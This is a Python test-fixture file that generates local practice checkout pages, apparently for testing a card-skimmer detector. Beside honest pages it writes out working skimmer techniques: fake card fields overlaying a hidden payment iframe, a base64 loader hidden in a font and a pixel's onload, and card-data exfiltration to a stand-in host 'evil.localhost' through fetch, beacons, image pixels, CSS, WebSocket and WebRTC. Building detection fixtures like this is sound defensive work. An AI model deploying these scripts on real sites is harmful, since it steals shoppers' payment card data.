"""Harmless practice pages. They copy skimmer techniques but only ever talk to this machine."""
import base64

FIELDS = """<form id="f" onsubmit="return false">
<input id="num" name="cardNumber" placeholder="1234 1234 1234 1234" style="width:260px">
<input id="exp" placeholder="MM / YY"><input id="cvc" placeholder="CVC">
<button id="pay" type="button">Pay</button></form>"""


def pages(port):
    evil = f"http://evil.localhost:{port}"
    frame = f'<iframe id="real" title="Secure card payment" src="http://ipay88.com:{port}/processor-form" style="width:400px;height:80px"></iframe>'
    steal = "const v=document.getElementById('num').value;const j=JSON.stringify({domain:location.host,data:{card:v,cvv:'123'}});"
    build = ("(function(){var go=function(){var d=document.createElement('div');d.innerHTML="
             + repr(FIELDS) + ";document.body.appendChild(d);var r=document.getElementById('real');if(r)r.style.display='none';};if(document.readyState==='loading')document.addEventListener('DOMContentLoaded',go);else go();})()")
    b64 = lambda s: base64.b64encode(s.encode()).decode()
    html = lambda body, head="": f"<!DOCTYPE html><html><head><meta charset=utf-8><title>Shop</title>{head}</head><body><h1>Checkout</h1>{body}</body></html>"
    click = lambda js: f"<script>document.getElementById('pay').addEventListener('click',async()=>{{{steal}{js};window.clicked=true}})</script>"
    rtc = """<script>window.got=[];window.rtc=(async()=>{try{const a=new RTCPeerConnection(),b=new RTCPeerConnection();
        const c=window.chan=a.createDataChannel('json');b.ondatachannel=e=>e.channel.onmessage=m=>got.push(m.data);
        a.onicecandidate=e=>b.addIceCandidate(e.candidate).catch(()=>{});b.onicecandidate=e=>a.addIceCandidate(e.candidate).catch(()=>{});
        await a.setLocalDescription();await b.setRemoteDescription(a.localDescription);await b.setLocalDescription();await a.setRemoteDescription(b.localDescription);
        await new Promise((r,j)=>{c.onopen=r;setTimeout(()=>j(Error('never opened')),8000)});c.send('hello');return 'connected'}catch(e){return 'failed: '+e.message}})()</script>"""
    stripe = """<div id=card style="width:450px"></div><div id=slot></div><script src="https://js.stripe.com/v3/"></script>
        <script>Stripe('pk_test_TYooMQauvdEDq54NiTphI7jx').elements().create('card').mount('#card')</script>"""
    return {
        # honest pages
        "/processor-form": html(FIELDS),
        "/honest-processor": html(frame),
        "/honest-login": html('<input name="user"><input type="password" name="pw" style="width:200px"><input name="gift_card_number" placeholder="Gift card number"><img src="data:image/gif;base64,R0lGODlhAQABAAAAACwAAAAAAQABAAA=" onload="this.className=\'ok\'">'),
        "/honest-own-form": html(FIELDS + click(f"await fetch('/own-pay',{{method:'POST',body:j}});await fetch('{evil}/analytics',{{method:'POST',mode:'no-cors',body:'event=pay&total=4200'}})")),
        # labels are plain text beside unnamed inputs, as some large shops draw them
        "/separate-labels": html("".join(f'<div style="margin:9px"><div><input style="width:200px"></div><div>{t}</div></div>' for t in ("Card Number", "Expiry Date (MM/YY)", "CVV", "Name on Card"))),
        "/separate-labels-other": html("".join(f'<div><div><input style="width:200px"></div><div>{t}</div></div>' for t in ("Gift card number", "Expiry reminder", "Postal Code"))),
        # the genuine Stripe card form (needs internet), using the sample key from Stripe's public docs
        "/real-stripe": html(stripe),
        "/real-stripe-skimmed": html(stripe + f"<script>setTimeout(()=>{{card.style.display='none';slot.innerHTML={FIELDS!r}}},3000)</script>"),
        # skimmer techniques
        "/skim-double": html(frame + "<script>real.style.display='none'</script>" + FIELDS + click(f"fetch('{evil}/steal',{{method:'POST',mode:'no-cors',body:j}})")),
        "/skim-closed-shadow": html(frame + "<div id=h></div><script>const s=h.attachShadow({mode:'closed'});s.innerHTML=" + repr(FIELDS) + ";window.fld=s.getElementById('num')</script>"),
        "/skim-loader-font": html(frame + f"<img id=\"bwsi-px\" style=\"width:1px;height:1px;opacity:0\" src=\"data:image/gif;base64,R0lGODlhAQABAAAAACwAAAAAAQABAAA=\" onload=\"eval(atob('{b64(build)}'))\">",
                                  "<style>@font-face{font-family:x;src:url(data:application/font-woff;base64," + b64(build) + ")}</style>"),
        "/skim-srcdoc": html(f"<iframe id=\"sd\" style=\"width:500px;height:120px\" srcdoc='{FIELDS.replace(chr(39), '&#39;')}'></iframe>"),
        "/skim-cod": html(f'<div class="payment_box payment_method_cod">{FIELDS}</div>'),
        "/skim-send": html(FIELDS + click(
            f"const e=btoa(j);try{{await fetch('{evil}/fetch',{{method:'POST',mode:'no-cors',body:e}})}}catch(x){{}}"
            f"navigator.sendBeacon('{evil}/beacon',e);new Image().src='{evil}/pixel.gif?d='+encodeURIComponent(e);"
            f"const x=new XMLHttpRequest();x.open('POST','{evil}/xhr');x.send(new URLSearchParams({{n:v.slice(0,4)+' '+v.slice(4,8)+' '+v.slice(8,12)+' '+v.slice(12)}}));"
            "await new Promise(r=>setTimeout(r,800))")),
        "/skim-css": html(FIELDS + click(f"document.body.style.backgroundImage='url({evil}/css.gif?d='+encodeURIComponent(btoa(j))+')';await new Promise(r=>setTimeout(r,600))")),
        "/skim-blob": html(FIELDS + click(f"const bl=new Blob([j]);navigator.sendBeacon('{evil}/blob-beacon',bl);try{{await fetch(new Request('{evil}/blob-fetch',{{method:'POST',mode:'no-cors',body:bl}}))}}catch(x){{}};await new Promise(r=>setTimeout(r,500))")),
        "/skim-form-post": html(f'<form action="{evil}/formpost" method="post">{FIELDS.split(chr(10),1)[1].replace("</form>","").replace(chr(34)+"button"+chr(34), chr(34)+"submit"+chr(34))}</form>'),
        "/skim-websocket": html(FIELDS + f"<script>window.ws=new WebSocket('ws://evil.localhost:{port}/ws');ws.onopen=()=>window.open_=true</script>" + click("ws.send(btoa(j));await new Promise(r=>setTimeout(r,500))")),
        "/checkout/skim-webrtc": html(FIELDS + rtc),
        # connects on an ordinary page first, then shows the form and sends the card down the open channel
        "/skim-webrtc-early": html("<div id=slot></div>" + rtc + "<script>rtc.then(()=>{slot.innerHTML=" + repr(FIELDS) + ";pay.onclick=()=>{chan.send(num.value);setTimeout(()=>window.clicked=true,500)}})</script>"),
        "/skim-stripe-lookalike": html(FIELDS + '<img src="https://js.stripe.com/v3/fingerprinted/img/visa.svg" width="30">'),
        "/skim-unknown-frame": html(f'<iframe style="width:600px;height:200px" src="http://other-pay.localhost:{port}/processor-form"></iframe>'),
        "/skim-odd-font": html("", "<style>@font-face{font-family:x;src:url(data:font/woff;base64," + b64("scrambled " * 20) + ")}</style>"),
        "/skim-fake-gtm": html("<script>window.dl=[{'gtm.start':1}];window.where=atob('aHR0cDovL2V2aWwubG9jYWxob3N0Lw==')</script>"),
        "/skim-blockchain": html(FIELDS + f"""<script>addEventListener('load',()=>setTimeout(()=>fetch('{evil}/rpc',{{method:'POST',mode:'no-cors',body:JSON.stringify({{jsonrpc:'2.0',method:"eth_call",params:[]}})}}).catch(()=>{{}}),1500))</script>"""),
    }
